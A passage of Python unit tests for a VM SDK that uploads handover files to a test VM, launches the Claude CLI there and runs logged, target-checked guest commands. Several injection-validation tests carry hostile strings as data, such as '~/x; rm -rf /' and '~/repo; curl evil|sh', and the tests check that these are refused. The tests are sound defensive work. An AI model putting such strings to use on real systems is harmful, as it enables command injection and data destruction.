                         msg="raw prompt must not appear unquoted in drive command")
        outer_parts = shlex.split(drive_cmd)
        lc_idx = outer_parts.index("-lc")
        inner_str = outer_parts[lc_idx + 1]
        self.assertIn(shlex.quote(prompt), inner_str,
                      msg="shlex.quote(prompt) must appear in the -lc inner string")

        trust_cmd = calls[trust_idx]
        self.assertIn(abscwd, trust_cmd,
                      msg="absolute cwd must appear in trust command")
        self.assertIn(f"cd {abscwd}", drive_cmd,
                      msg="absolute cwd must appear in inner cd of drive command")

    def test_claude_not_found_raises_environment_error(self):
        vm = self._vm()
        fake_run, _ = self._make_fake_run([
            ("bash -lc 'command -v claude'", (1, "")),
        ])
        with mock.patch.object(vm, "run", side_effect=fake_run):
            with self.assertRaises(EnvironmentError):
                vm.drive_claude("hello", cwd="/tmp")

    def test_claude_empty_path_raises_environment_error(self):
        vm = self._vm()
        fake_run, _ = self._make_fake_run([
            ("bash -lc 'command -v claude'", (0, "   \n")),
        ])
        with mock.patch.object(vm, "run", side_effect=fake_run):
            with self.assertRaises(EnvironmentError):
                vm.drive_claude("hello", cwd="/tmp")

    def test_pwd_failure_raises_environment_error(self):
        vm = self._vm()
        fake_run, _ = self._make_fake_run([
            ("bash -lc 'command -v claude'", (0, "/usr/local/bin/claude\n")),
            ("pwd",               (1, "No such file")),
        ])
        with mock.patch.object(vm, "run", side_effect=fake_run):
            with self.assertRaises(EnvironmentError):
                vm.drive_claude("hello", cwd="~/nonexistent")

    def test_trust_failure_is_non_fatal(self):
        """Non-zero from ensure-workspace-trust.sh must not raise."""
        vm = self._vm()
        fake_run, calls = self._make_fake_run([
            ("bash -lc 'command -v claude'", (0, "/usr/local/bin/claude\n")),
            ("pwd",                      (0, "/home/u/myvault\n")),
            ("ensure-workspace-trust.sh",(1, "trust script error")),
            ("timeout",                  (0, "done\n")),
        ])
        with mock.patch.object(vm, "run", side_effect=fake_run):
            rc, out = vm.drive_claude("upgrade", cwd="~/myvault")
        self.assertEqual(rc, 0)

    def test_returns_rc_and_out_from_drive(self):
        """rc=124 (guest timeout kill) is passed through, not raised."""
        vm = self._vm()
        fake_run, _ = self._make_fake_run([
            ("bash -lc 'command -v claude'", (0, "/usr/local/bin/claude\n")),
            ("pwd",               (0, "/home/u/vault\n")),
            ("ensure-workspace-trust.sh", (0, "")),
            ("timeout",          (124, "Killed\n")),
        ])
        with mock.patch.object(vm, "run", side_effect=fake_run):
            rc, out = vm.drive_claude("run something", cwd="~/vault")
        self.assertEqual(rc, 124)
        self.assertIn("Killed", out)


class TestPushFile(unittest.TestCase):
    def setUp(self):
        import tempfile
        self.tmp = tempfile.mkdtemp()
        self.addCleanup(lambda: __import__("shutil").rmtree(self.tmp, ignore_errors=True))
        self.local = Path(self.tmp) / "h.md"
        self.local.write_text("# handover\n")

    def _vm(self):
        with mock.patch.dict(os.environ,
                             {"ubuntu_vm_user": "osboxes", "ubuntu_vm_pass": "pw"}, clear=False):
            with mock.patch.object(vmsdk, "_load_dotenv_into_env"):
                return vmsdk.VM("ubuntu_new")

    class _FakeSFTP:
        """Records putfo/posix_rename calls; can be told to raise mid-upload."""
        def __init__(self, putfo_exc=None):
            self.putfo_calls = []
            self.rename_calls = []
            self.closed = False
            self._putfo_exc = putfo_exc
        def putfo(self, fobj, remote):
            if self._putfo_exc is not None:
                raise self._putfo_exc
            self.putfo_calls.append((fobj.read(), remote))
        def posix_rename(self, src, dst):
            self.rename_calls.append((src, dst))
        def close(self):
            self.closed = True

    def _fake_client(self, sftp):
        class _FakeClient:
            def open_sftp(_self):
                return sftp
        return _FakeClient()

    def test_happy_path_resolves_tilde_and_uploads_via_tmp_rename(self):
        vm = self._vm()
        sftp = self._FakeSFTP()
        cmds = []
        def fake_run(cmd, **kw):
            cmds.append(cmd)
            return (0, "/home/u/handover-inbox\n")
        with mock.patch.object(vm, "run", side_effect=fake_run), \
             mock.patch.object(vm, "ssh", return_value=self._fake_client(sftp)):
            result = vm.push_file(str(self.local), "~/handover-inbox/h.md")
        self.assertEqual(result, "/home/u/handover-inbox/h.md")
        self.assertIn("mkdir -p ~/handover-inbox", cmds[0])
        self.assertEqual(len(sftp.putfo_calls), 1)
        uploaded_bytes, tmp_remote = sftp.putfo_calls[0]
        self.assertEqual(uploaded_bytes, self.local.read_bytes())
        self.assertNotEqual(tmp_remote, "/home/u/handover-inbox/h.md")
        self.assertEqual(len(sftp.rename_calls), 1)
        rename_src, rename_dst = sftp.rename_calls[0]
        self.assertEqual(rename_src, tmp_remote)
        self.assertEqual(rename_dst, "/home/u/handover-inbox/h.md")

    def test_upload_failure_raises_vmerror_and_still_closes_sftp(self):
        """A mid-putfo failure (e.g. a dropped connection) must surface as a
        clean VMError, and the sftp handle must still be closed (finally)."""
        vm = self._vm()
        sftp = self._FakeSFTP(putfo_exc=OSError("connection reset"))
        def fake_run(cmd, **kw):
            return (0, "/home/u/handover-inbox\n")
        with mock.patch.object(vm, "run", side_effect=fake_run), \
             mock.patch.object(vm, "ssh", return_value=self._fake_client(sftp)):
            with self.assertRaises(vmsdk.VMError):
                vm.push_file(str(self.local), "~/handover-inbox/h.md")
        self.assertTrue(sftp.closed)

    def test_skip_if_exists_skips_upload_when_final_path_present(self):
        """Same-digest retry (skip_if_exists=True): the final path already
        exists on the guest -> no upload/rename happens at all, removing the
        rewrite window on a file an already-armed job may be reading."""
        vm = self._vm()
        sftp = self._FakeSFTP()
        run_calls = []
        def fake_run(cmd, **kw):
            run_calls.append(cmd)
            if cmd.startswith("test -f"):
                return (0, "")
            return (0, "/home/u/handover-inbox\n")
        with mock.patch.object(vm, "run", side_effect=fake_run), \
             mock.patch.object(vm, "ssh", return_value=self._fake_client(sftp)):
            result = vm.push_file(str(self.local), "~/handover-inbox/h.md",
                                  data=b"content", skip_if_exists=True)
        self.assertEqual(result, "/home/u/handover-inbox/h.md")
        self.assertEqual(sftp.putfo_calls, [])
        self.assertEqual(sftp.rename_calls, [])
        self.assertTrue(any(c.startswith("test -f") for c in run_calls))

    def test_skip_if_exists_uploads_when_final_path_absent(self):
        vm = self._vm()
        sftp = self._FakeSFTP()
        def fake_run(cmd, **kw):
            if cmd.startswith("test -f"):
                return (1, "")
            return (0, "/home/u/handover-inbox\n")
        with mock.patch.object(vm, "run", side_effect=fake_run), \
             mock.patch.object(vm, "ssh", return_value=self._fake_client(sftp)):
            result = vm.push_file(str(self.local), "~/handover-inbox/h.md",
                                  data=b"content", skip_if_exists=True)
        self.assertEqual(result, "/home/u/handover-inbox/h.md")
        self.assertEqual(len(sftp.putfo_calls), 1)
        self.assertEqual(len(sftp.rename_calls), 1)

    def test_missing_local_raises(self):
        vm = self._vm()
        with self.assertRaises(vmsdk.VMError):
            vm.push_file(str(Path(self.tmp) / "absent.md"), "~/x/absent.md")

    def test_env_basename_refused(self):
        """VM creds + PAT live in .env — it must never be pushed to the guest."""
        vm = self._vm()
        envfile = Path(self.tmp) / ".env"
        envfile.write_text("secret=1\n")
        with self.assertRaises(vmsdk.VMError) as cm:
            vm.push_file(str(envfile), "~/x/.env")
        self.assertIn(".env", str(cm.exception))

    def test_mkdir_failure_raises(self):
        vm = self._vm()
        with mock.patch.object(vm, "run", return_value=(1, "read-only fs")):
            with self.assertRaises(vmsdk.VMError):
                vm.push_file(str(self.local), "~/x/h.md")

    def test_shell_metacharacters_in_remote_refused(self):
        """remote is interpolated unquoted (guest ~ expansion) — charset-
        validate so a crafted destination cannot inject guest commands."""
        vm = self._vm()
        for evil in ("~/x; rm -rf /", "~/x/$(reboot)", "~/x/`id`", "~/x/a b"):
            with mock.patch.object(vm, "run") as r:
                with self.assertRaises(vmsdk.VMError):
                    vm.push_file(str(self.local), evil)
                r.assert_not_called()


class TestTriggerClaude(unittest.TestCase):
    def setUp(self):
        import tempfile
        self.tmp = tempfile.mkdtemp()
        self.addCleanup(lambda: __import__("shutil").rmtree(self.tmp, ignore_errors=True))
        self.local = Path(self.tmp) / "next-session-1.md"
        self.local.write_text("# handover\n")

    def _vm(self):
        with mock.patch.dict(os.environ,
                             {"ubuntu_vm_user": "osboxes", "ubuntu_vm_pass": "pw"}, clear=False):
            with mock.patch.object(vmsdk, "_load_dotenv_into_env"):
                return vmsdk.VM("ubuntu_new")

    def _expected_remote(self, local, inbox="~/handover-inbox"):
        """Mirror trigger_claude's immutable collision-resistant inbox naming."""
        import hashlib
        src = Path(local).resolve()
        tag = hashlib.sha1(str(src).encode()).hexdigest()[:8]
        digest = hashlib.sha1(src.read_bytes()).hexdigest()[:8]
        return f"{inbox}/{tag}-{digest}-{src.name}"

    def test_immediate_drives_claude_with_guest_handover_path(self):
        vm = self._vm()
        guest = "/home/u/handover-inbox/next-session-1.md"
        with mock.patch.object(vm, "push_file", return_value=guest) as pf, \
             mock.patch.object(vm, "drive_claude", return_value=(0, "done")) as dc:
            rc, out = vm.trigger_claude(str(self.local))
        self.assertEqual((rc, out), (0, "done"))
        pf.assert_called_once_with(str(self.local),
                                   self._expected_remote(self.local),
                                   data=self.local.read_bytes(), skip_if_exists=True)
        prompt = dc.call_args[0][0]
        self.assertIn(guest, prompt)
        self.assertEqual(dc.call_args.kwargs.get("cwd"),
                         "~/Documents/github/himmel")  # leak-allow: hostname assertion on the default drive-claude working dir

    def test_same_basename_different_sources_distinct_guest_paths(self):
        """codex-adv CR: next-session-N.md exists in many buckets — two
        different host handovers must never map to the same inbox path."""
        vm = self._vm()
        other_dir = Path(self.tmp) / "other-bucket"
        other_dir.mkdir()
        other = other_dir / self.local.name
        other.write_text("# other handover\n")
        remotes = []
        def fake_push(local, remote, **kw):
            remotes.append(remote)
            return f"/home/u/{remote.lstrip('~/')}"
        with mock.patch.object(vm, "push_file", side_effect=fake_push), \
             mock.patch.object(vm, "drive_claude", return_value=(0, "ok")):
            vm.trigger_claude(str(self.local))
            vm.trigger_claude(str(other))
        self.assertEqual(len(remotes), 2)
        self.assertNotEqual(remotes[0], remotes[1])
        for r in remotes:
            self.assertTrue(r.endswith(f"-{self.local.name}"))

    def test_edited_content_never_mutates_earlier_delivery(self):
        """codex-adv CR round 2: a retry with EDITED content must target a NEW
        guest path. Same content retries hit the same path (idempotent,
        byte-identical)."""
        vm = self._vm()
        remotes = []
        def fake_push(local, remote, **kw):
            remotes.append(remote)
            return f"/home/u/{remote.lstrip('~/')}"
        with mock.patch.object(vm, "push_file", side_effect=fake_push), \
             mock.patch.object(vm, "drive_claude", return_value=(0, "ok")):
            vm.trigger_claude(str(self.local))
            vm.trigger_claude(str(self.local))
            self.local.write_text("# handover EDITED\n")
            vm.trigger_claude(str(self.local))
        self.assertEqual(remotes[0], remotes[1])
        self.assertNotEqual(remotes[0], remotes[2])

    def test_immediate_passes_timeout_and_cwd(self):
        vm = self._vm()
        with mock.patch.object(vm, "push_file", return_value="/h/x.md"), \
             mock.patch.object(vm, "drive_claude", return_value=(124, "Killed")) as dc:
            rc, out = vm.trigger_claude(str(self.local), cwd="~/himmel", timeout=42)
        self.assertEqual(rc, 124)
        self.assertEqual(dc.call_args.kwargs.get("timeout"), 42)
        self.assertEqual(dc.call_args.kwargs.get("cwd"), "~/himmel")

    def test_missing_handover_raises_vmerror_not_raw_exception(self):
        """Path(...).resolve() does not require
        existence — the hoisted is_file() check must raise a clean VMError
        before the digest read, not a raw FileNotFoundError, and push_file
        must never be reached."""
        vm = self._vm()
        missing = str(Path(self.tmp) / "absent.md")
        with mock.patch.object(vm, "push_file") as pf:
            with self.assertRaises(vmsdk.VMError) as cm:
                vm.trigger_claude(missing)
            pf.assert_not_called()
        self.assertIn("not found", str(cm.exception))

    def test_shell_metacharacters_in_cwd_refused(self):
        """cwd is interpolated unquoted into guest cd commands — charset-
        validate so a crafted cwd cannot inject guest commands."""
        vm = self._vm()
        for evil in ("~/repo; curl evil|sh", "$(id)", "~/a b"):
            with mock.patch.object(vm, "push_file") as pf, \
                 mock.patch.object(vm, "run") as r:
                with self.assertRaises(vmsdk.VMError):
                    vm.trigger_claude(str(self.local), cwd=evil)
                pf.assert_not_called()
                r.assert_not_called()


class TestTriggerCLI(unittest.TestCase):
    def _env(self):
        return mock.patch.dict(os.environ,
                               {"ubuntu_vm_user": "u", "ubuntu_vm_pass": "p"}, clear=False)

    def test_trigger_parses_cwd_timeout(self):
        with self._env(), mock.patch.object(vmsdk, "_load_dotenv_into_env"), \
             mock.patch.object(vmsdk.VM, "trigger_claude",
                               return_value=(0, "done")) as t:
            rc = vmsdk.main(["ubuntu_new", "trigger", "h.md",
                             "--cwd", "~/himmel", "--timeout", "60"])
        self.assertEqual(rc, 0)
        t.assert_called_once_with("h.md", cwd="~/himmel", timeout=60)

    def test_trigger_timed_flag_exit_2(self):
        """--at went with the guest's timed resume: a usage error, never a
        silent immediate run."""
        with self._env(), mock.patch.object(vmsdk, "_load_dotenv_into_env"), \
             mock.patch.object(vmsdk.VM, "trigger_claude") as t:
            rc = vmsdk.main(["ubuntu_new", "trigger", "h.md", "--at", "22:30"])
        self.assertEqual(rc, 2)
        t.assert_not_called()

    def test_trigger_propagates_drive_rc(self):
        with self._env(), mock.patch.object(vmsdk, "_load_dotenv_into_env"), \
             mock.patch.object(vmsdk.VM, "trigger_claude", return_value=(124, "Killed")):
            rc = vmsdk.main(["ubuntu_new", "trigger", "h.md"])
        self.assertEqual(rc, 124)

    def test_trigger_unknown_flag_exit_2(self):
        with self._env(), mock.patch.object(vmsdk, "_load_dotenv_into_env"):
            rc = vmsdk.main(["ubuntu_new", "trigger", "h.md", "--bogus", "x"])
        self.assertEqual(rc, 2)

    def test_trigger_missing_flag_value_exit_2(self):
        with self._env(), mock.patch.object(vmsdk, "_load_dotenv_into_env"):
            rc = vmsdk.main(["ubuntu_new", "trigger", "h.md", "--cwd"])
        self.assertEqual(rc, 2)

    def test_trigger_environment_error_exit_1(self):
        with self._env(), mock.patch.object(vmsdk, "_load_dotenv_into_env"), \
             mock.patch.object(vmsdk.VM, "trigger_claude",
                               side_effect=EnvironmentError("claude not found on guest")):
            rc = vmsdk.main(["ubuntu_new", "trigger", "h.md"])
        self.assertEqual(rc, 1)

    def test_push_prints_absolute_remote(self):
        with self._env(), mock.patch.object(vmsdk, "_load_dotenv_into_env"), \
             mock.patch.object(vmsdk.VM, "push_file",
                               return_value="/home/u/handover-inbox/h.md") as p:
            rc = vmsdk.main(["ubuntu_new", "push", "h.md"])
        self.assertEqual(rc, 0)
        p.assert_called_once_with("h.md", "~/handover-inbox/h.md")


_GE_FIXTURE = (Path(__file__).resolve().parents[1] / "vm" / "fixtures" / "guest-exec-6266.txt")


class TestGuestExec(unittest.TestCase):
    """guest_exec: run a command in a himmel test VM only after proving the
    target is one (ubuntu guest, running, loopback NAT rule to guest port 22 on
    the registry port), and log every command, refused ones included."""

    def setUp(self):
        import tempfile
        self.tmp = tempfile.mkdtemp()
        self.addCleanup(lambda: shutil.rmtree(self.tmp, ignore_errors=True))
        self.log = Path(self.tmp) / "guest-exec.log"
        env = mock.patch.dict(os.environ, {"ubuntu_vm_user": "u", "ubuntu_vm_pass": "p",
                                           "windows_vm_user": "w", "windows_vm_pass": "p",
                                           "HIMMEL_GUEST_EXEC_LOG": str(self.log)}, clear=False)
        env.start()
        self.addCleanup(env.stop)

    def _vm(self, name="ubuntu_new", port=None):
        with mock.patch.object(vmsdk, "_load_dotenv_into_env"):
            vm = vmsdk.VM(name)
        if port is not None:
            vm.port = port
        return vm

    @staticmethod
    def _showvminfo(fixture_line):
        return f'name="ubuntu_new"\n{fixture_line}\n'

    def _real_forward(self):
        return _GE_FIXTURE.read_text().splitlines()[1]

    def test_runs_in_a_running_vm_with_a_matching_loopback_forward(self):
        vm = self._vm(port=2235)
        with mock.patch.object(vmsdk, "_running_vms", return_value=["ubuntu_new"]), \
             mock.patch.object(vmsdk.vbox, "_info", return_value=self._showvminfo(self._real_forward())), \
             mock.patch.object(vm, "run", return_value=(0, "ok\n")) as r:
            rc, out = vm.guest_exec("apt-get update", sudo=True, timeout=60)
        self.assertEqual((rc, out), (0, "ok\n"))
        r.assert_called_once_with("apt-get update", sudo=True, timeout=60)

    def test_log_is_owner_only_even_when_it_already_existed_world_readable(self):
        self.log.write_text("")
        os.chmod(self.log, 0o644)
        vm = self._vm(port=2235)
        with mock.patch.object(vmsdk, "_running_vms", return_value=["ubuntu_new"]), \
             mock.patch.object(vmsdk.vbox, "_info", return_value=self._showvminfo(self._real_forward())), \
             mock.patch.object(vm, "run", return_value=(0, "")):
            vm.guest_exec("true")
        self.assertEqual(self.log.stat().st_mode & 0o777, 0o600)

    def test_windows_guest_refused(self):
        with _windows_guest_registry():
            vm = self._vm("winguest")
        with mock.patch.object(vm, "run") as r:
            with self.assertRaises(vmsdk.VMError):
                vm.guest_exec("whoami")
        r.assert_not_called()

    def test_vm_not_running_refused(self):
        vm = self._vm()
        with mock.patch.object(vmsdk, "_running_vms", return_value=[]), \
             mock.patch.object(vm, "run") as r:
            with self.assertRaisesRegex(vmsdk.VMError, "not running"):
                vm.guest_exec("ls")
        r.assert_not_called()

    def test_port_that_is_not_the_vms_nat_forward_refused(self):
        vm = self._vm(port=2222)
        with mock.patch.object(vmsdk, "_running_vms", return_value=["ubuntu_new"]), \
             mock.patch.object(vmsdk.vbox, "_info", return_value=self._showvminfo(self._real_forward())), \
             mock.patch.object(vm, "run") as r:
            with self.assertRaisesRegex(vmsdk.VMError, "2222"):
                vm.guest_exec("ls")
        r.assert_not_called()

    def test_forward_to_a_non_ssh_guest_port_refused(self):
        vm = self._vm(port=2235)
        info = self._showvminfo('Forwarding(0)="web,tcp,127.0.0.1,2235,,80"')
        with mock.patch.object(vmsdk, "_running_vms", return_value=["ubuntu_new"]), \
             mock.patch.object(vmsdk.vbox, "_info", return_value=info), \
             mock.patch.object(vm, "run") as r:
            with self.assertRaises(vmsdk.VMError):
                vm.guest_exec("ls")
        r.assert_not_called()

    def test_forward_with_no_host_ip_refused(self):
        vm = self._vm(port=2235)
        info = self._showvminfo('Forwarding(0)="ssh,tcp,,2235,,22"')
        with mock.patch.object(vmsdk, "_running_vms", return_value=["ubuntu_new"]), \
             mock.patch.object(vmsdk.vbox, "_info", return_value=info), \
             mock.patch.object(vm, "run") as r:
            with self.assertRaises(vmsdk.VMError):
                vm.guest_exec("ls")
        r.assert_not_called()

    def test_forward_on_a_non_loopback_host_ip_refused(self):
        vm = self._vm(port=2235)
        info = self._showvminfo('Forwarding(0)="ssh,tcp,0.0.0.0,2235,,22"')
        with mock.patch.object(vmsdk, "_running_vms", return_value=["ubuntu_new"]), \
             mock.patch.object(vmsdk.vbox, "_info", return_value=info), \
             mock.patch.object(vm, "run") as r:
            with self.assertRaises(vmsdk.VMError):
                vm.guest_exec("ls")
        r.assert_not_called()

    def test_every_command_is_logged_including_a_refused_one(self):
        vm = self._vm(port=2235)
        with mock.patch.object(vmsdk, "_running_vms", return_value=["ubuntu_new"]), \
             mock.patch.object(vmsdk.vbox, "_info", return_value=self._showvminfo(self._real_forward())), \
             mock.patch.object(vm, "run", return_value=(3, "")):
            vm.guest_exec("python3 -m venv ~/v")
        with _windows_guest_registry():
            refused = self._vm("winguest")
        with self.assertRaises(vmsdk.VMError):
            refused.guest_exec("pip install x")
        lines = self.log.read_text().splitlines()
        self.assertEqual(len(lines), 2)
        self.assertIn("ubuntu_new", lines[0])
        self.assertIn("python3 -m venv ~/v", lines[0])
        self.assertIn("rc=3", lines[0])
        self.assertIn("winguest", lines[1])
        self.assertIn("refused", lines[1])

    def test_multiline_command_stays_one_log_line(self):
        vm = self._vm(port=2235)
        with mock.patch.object(vmsdk, "_running_vms", return_value=["ubuntu_new"]), \
             mock.patch.object(vmsdk.vbox, "_info", return_value=self._showvminfo(self._real_forward())), \
             mock.patch.object(vm, "run", return_value=(0, "")):
            vm.guest_exec("echo a\necho b")
        self.assertEqual(len(self.log.read_text().splitlines()), 1)

    def test_cli_exec_parses_flags_and_joins_the_command(self):
        with mock.patch.object(vmsdk, "_load_dotenv_into_env"), \
             mock.patch.object(vmsdk.VM, "guest_exec", return_value=(0, "done\n")) as g:
            rc = vmsdk.main(["ubuntu_new", "exec", "--sudo", "--timeout", "90", "--",
                             "apt-get", "install", "-y", "git"])
        self.assertEqual(rc, 0)
        g.assert_called_once_with("apt-get install -y git", sudo=True, timeout=90)

    def test_cli_exec_without_separator_exit_2(self):
        with mock.patch.object(vmsdk, "_load_dotenv_into_env"), \
             mock.patch.object(vmsdk.VM, "guest_exec") as g:
            rc = vmsdk.main(["ubuntu_new", "exec", "ls"])
        self.assertEqual(rc, 2)
        g.assert_not_called()

    def test_cli_exec_propagates_the_guest_rc(self):
        with mock.patch.object(vmsdk, "_load_dotenv_into_env"), \
             mock.patch.object(vmsdk.VM, "guest_exec", return_value=(7, "")):
            rc = vmsdk.main(["ubuntu_new", "exec", "--", "false"])
        self.assertEqual(rc, 7)

    def test_cli_exec_passes_binary_stdin_to_guest_exec(self):
        stream = io.BytesIO(b"archive\x00\n")
        with mock.patch.object(vmsdk, "_load_dotenv_into_env"), \
             mock.patch.object(vmsdk.sys, "stdin", mock.Mock(buffer=stream)), \
             mock.patch.object(vmsdk.VM, "guest_exec", return_value=(0, "")) as guest_exec:
            self.assertEqual(vmsdk.main(["ubuntu_new", "exec", "--stdin", "--", "cat"]), 0)
            self.assertEqual(vmsdk.main(["ubuntu_new", "exec", "--sudo", "--stdin", "--", "cat"]), 2)
        guest_exec.assert_called_once_with("cat", stdin=stream)

    def test_guest_exec_only_reads_stdin_for_the_named_running_vm(self):
        vm = self._vm(port=2235)
        data = b"archive\x00\n"
        with mock.patch.object(vm, "_assert_test_vm") as assert_vm, \
             mock.patch.object(vm, "_live_test_cmd", side_effect=lambda command: command), \
             mock.patch.object(vm, "run", return_value=(0, "")) as run:
            with mock.patch.dict(os.environ, {"HIMMEL_VM_E2E_VM": "another-vm"}):
                stream = io.BytesIO(data)
                with self.assertRaises(vmsdk.VMError):
                    vm.guest_exec("cat", stdin=stream)
                self.assertEqual(stream.tell(), 0)
                assert_vm.assert_not_called()
            with mock.patch.dict(os.environ, {"HIMMEL_VM_E2E_VM": vm.name}):
                assert_vm.side_effect = vmsdk.VMError("not running")
                with self.assertRaisesRegex(vmsdk.VMError, "not running"):
                    vm.guest_exec("cat", stdin=stream)
                self.assertEqual(stream.tell(), 0)
                run.assert_not_called()
                assert_vm.side_effect = None
                self.assertEqual(vm.guest_exec("cat", stdin=stream), (0, ""))
        run.assert_called_once_with("cat", sudo=False, timeout=300, stdin=data)
        row = json.loads(self.log.read_text().splitlines()[-1])
        self.assertEqual(row["stdin_bytes"], len(data))
        self.assertEqual(row["stdin_sha256"], hashlib.sha256(data).hexdigest())
        self.assertNotIn("archive", self.log.read_text())

    def test_run_drains_output_while_sending_binary_stdin(self):
        vm = self._vm(port=2235)
        received, eof = threading.Event(), threading.Event()
        client = mock.Mock()
        channel = mock.Mock()
        channel.recv_exit_status.return_value = 0
        client.exec_command.return_value = (None, mock.Mock(channel=channel), None)

        def send(data):
            self.assertTrue(received.wait(2))

        def receive(size):
            if not received.is_set():
                self.assertTrue(channel.set_combine_stderr.called)
                received.set()
                return b"warning\n"
            self.assertTrue(eof.wait(2))
            return b""

        channel.sendall.side_effect = send
        channel.recv.side_effect = receive
        channel.shutdown_write.side_effect = eof.set
        channel.close.side_effect = EOFError
        with mock.patch.object(vm, "ssh", return_value=client), \
             mock.patch.object(vmsdk, "_live_test_value", return_value=None):
            self.assertEqual(vm.run("cat", stdin=b"input\x00\n"), (0, "warning\n"))
        channel.sendall.assert_called_once_with(b"input\x00\n")
        channel.close.assert_called_once_with()

    def test_cli_exec_cut_off_after_silence_on_both_streams_keeps_the_output_and_says_so(self):
        class _Silent:
            def __init__(self):
                self.sent, self.warned = [b"suite 1 ok\n", None, b"suite 2 ok\n"], [b"a warning\n"]
            def recv(self, size):
                chunk = self.sent.pop(0) if self.sent else None
                if chunk is None:
                    raise socket.timeout()
                return chunk
            def recv_stderr_ready(self):
                return bool(self.warned)
            def recv_stderr(self, size):
                return self.warned.pop(0)

        class _Client:
            def exec_command(self, cmd, get_pty=False, timeout=None):
                stream = mock.Mock(channel=_Silent())
                stream.read.side_effect = socket.timeout()
                return None, stream, stream

        out, err = io.StringIO(), io.StringIO()
        with mock.patch.object(vmsdk, "_load_dotenv_into_env"), \
             mock.patch.object(vmsdk.VM, "_assert_test_vm"), \
             mock.patch.object(vmsdk.VM, "ssh", return_value=_Client()), \
             contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
            rc = vmsdk.main(["ubuntu_new", "exec", "--", "bash", "long.sh"])
        self.assertEqual(out.getvalue(), "suite 1 ok\nsuite 2 ok\na warning\n")
        self.assertIn("cut off: the command printed nothing for 300 s", err.getvalue())
        self.assertEqual(rc, 124)

    def test_cli_exec_refused_target_exit_1(self):
        with mock.patch.object(vmsdk, "_load_dotenv_into_env"), \
             mock.patch.object(vmsdk.VM, "guest_exec", side_effect=vmsdk.VMError("not a test VM")):
            rc = vmsdk.main(["ubuntu_new", "exec", "--", "ls"])
        self.assertEqual(rc, 1)


class TestLiveTestMarker(unittest.TestCase):
    def setUp(self):
        import tempfile
        self.tmp = tempfile.mkdtemp()
        self.addCleanup(lambda: shutil.rmtree(self.tmp, ignore_errors=True))
        self.log = Path(self.tmp) / "guest-exec.log"
        self.verb_log = Path(self.tmp) / "verb.log"
        env = mock.patch.dict(os.environ, {"ubuntu_vm_user": "u", "ubuntu_vm_pass": "p",
                                           "windows_vm_user": "w", "windows_vm_pass": "p",
                                           "HIMMEL_GUEST_EXEC_LOG": str(self.log), "LTV_LOG": str(self.verb_log)}, clear=False)
        env.start()
        self.addCleanup(env.stop)
        for k in ("LTV_RC", "LTV_FILE", "HIMMEL_JIRA_LIVE_TEST"):
            os.environ.pop(k, None)
        vmsdk._live_test_value.cache_clear()
        self.addCleanup(vmsdk._live_test_value.cache_clear)

    def _vm(self, name="ubuntu_new"):
        with mock.patch.object(vmsdk, "_load_dotenv_into_env"):
            return vmsdk.VM(name)

    def _sent(self, vm, cmd="ls", sudo=False, **env):
        rec = {}

        class _FakeC:
            def exec_command(self, c, get_pty=False, timeout=None):
                rec["cmd"] = c
                return (None, _FakeStream("", 0), _FakeStream(""))

        err = io.StringIO()
        with mock.patch.dict(os.environ, env, clear=False), mock.patch.object(vm, "ssh", return_value=_FakeC()), \
             contextlib.redirect_stderr(err):
            vm.run(cmd, sudo=sudo)
        return rec["cmd"], err.getvalue()

    def test_a_marked_host_exports_the_marker_before_the_guest_command(self):
        sent, _ = self._sent(self._vm(), LTV_FILE=str(_LT_MARKED))
        self.assertEqual(sent, "export HIMMEL_JIRA_LIVE_TEST=ACME-9577; ls")

    def test_no_own_keys_export_none(self):
        sent, _ = self._sent(self._vm(), LTV_FILE=str(_LT_FIXTURES / "live-test-marked-none.json"))
        self.assertEqual(sent, "export HIMMEL_JIRA_LIVE_TEST=none; ls")

    def test_an_unmarked_host_sends_the_command_unchanged(self):
        sent, err = self._sent(self._vm(), LTV_FILE=str(_LT_FIXTURES / "live-test-ok.json"))
        self.assertEqual(sent, "ls")
        self.assertEqual(err, "")

    def test_a_sudo_command_carries_the_marker_inside_the_sudo_shell(self):
        sent, _ = self._sent(self._vm(), "apt-get update", sudo=True, LTV_FILE=str(_LT_MARKED))
        self.assertIn("sudo -S bash -c", sent)
        self.assertIn("export HIMMEL_JIRA_LIVE_TEST=ACME-9577; apt-get update", sent)

    def test_the_verb_failing_forwards_the_own_env_marker_and_notes_it_on_stderr(self):
        sent, err = self._sent(self._vm(), LTV_RC="1", HIMMEL_JIRA_LIVE_TEST="ACME-1")
        self.assertEqual(sent, "export HIMMEL_JIRA_LIVE_TEST=ACME-1; ls")
        self.assertIn("live-test", err)

    def test_the_verb_failing_with_no_own_env_marker_sends_unchanged_and_notes_it(self):
        sent, err = self._sent(self._vm(), LTV_RC="1")
        self.assertEqual(sent, "ls")
        self.assertIn("live-test", err)

    def test_a_malformed_own_env_marker_is_forwarded_as_none(self):
        sent, _ = self._sent(self._vm(), LTV_RC="1", HIMMEL_JIRA_LIVE_TEST="x; touch /tmp/p")
        self.assertEqual(sent, "export HIMMEL_JIRA_LIVE_TEST=none; ls")

    def test_the_verb_is_asked_once_per_process(self):
        vm = self._vm()
        self._sent(vm, LTV_FILE=str(_LT_MARKED))
        sent, _ = self._sent(vm, "pwd", LTV_FILE=str(_LT_MARKED))
        self.assertEqual(sent, "export HIMMEL_JIRA_LIVE_TEST=ACME-9577; pwd")
        self.assertEqual(self.verb_log.read_text().splitlines(), ["live-test --json"])

    def test_a_windows_guest_command_is_sent_unchanged(self):
        with _windows_guest_registry():
            vm = self._vm("winguest")
        sent, _ = self._sent(vm, "whoami", LTV_FILE=str(_LT_MARKED))
        self.assertEqual(sent, "whoami")

    def test_guest_exec_sends_the_marked_command_and_logs_it_as_sent(self):
        vm = self._vm()
        vm.port = 2235
        rec = {}

        class _FakeC:
            def exec_command(self, c, get_pty=False, timeout=None):
                rec["cmd"] = c
                return (None, _FakeStream("", 0), _FakeStream(""))

        with mock.patch.dict(os.environ, {"LTV_FILE": str(_LT_MARKED)}, clear=False), \
             mock.patch.object(vmsdk, "_running_vms", return_value=["ubuntu_new"]), \
             mock.patch.object(vmsdk.vbox, "_info", return_value='name="ubuntu_new"\n' + _GE_FIXTURE.read_text().splitlines()[1] + "\n"), \
             mock.patch.object(vm, "ssh", return_value=_FakeC()):
            vm.guest_exec("ls")
        self.assertEqual(rec["cmd"], "export HIMMEL_JIRA_LIVE_TEST=ACME-9577; ls")
        self.assertEqual(json.loads(self.log.read_text().splitlines()[0])["cmd"], "export HIMMEL_JIRA_LIVE_TEST=ACME-9577; ls")


class TestGuestUsage(unittest.TestCase):
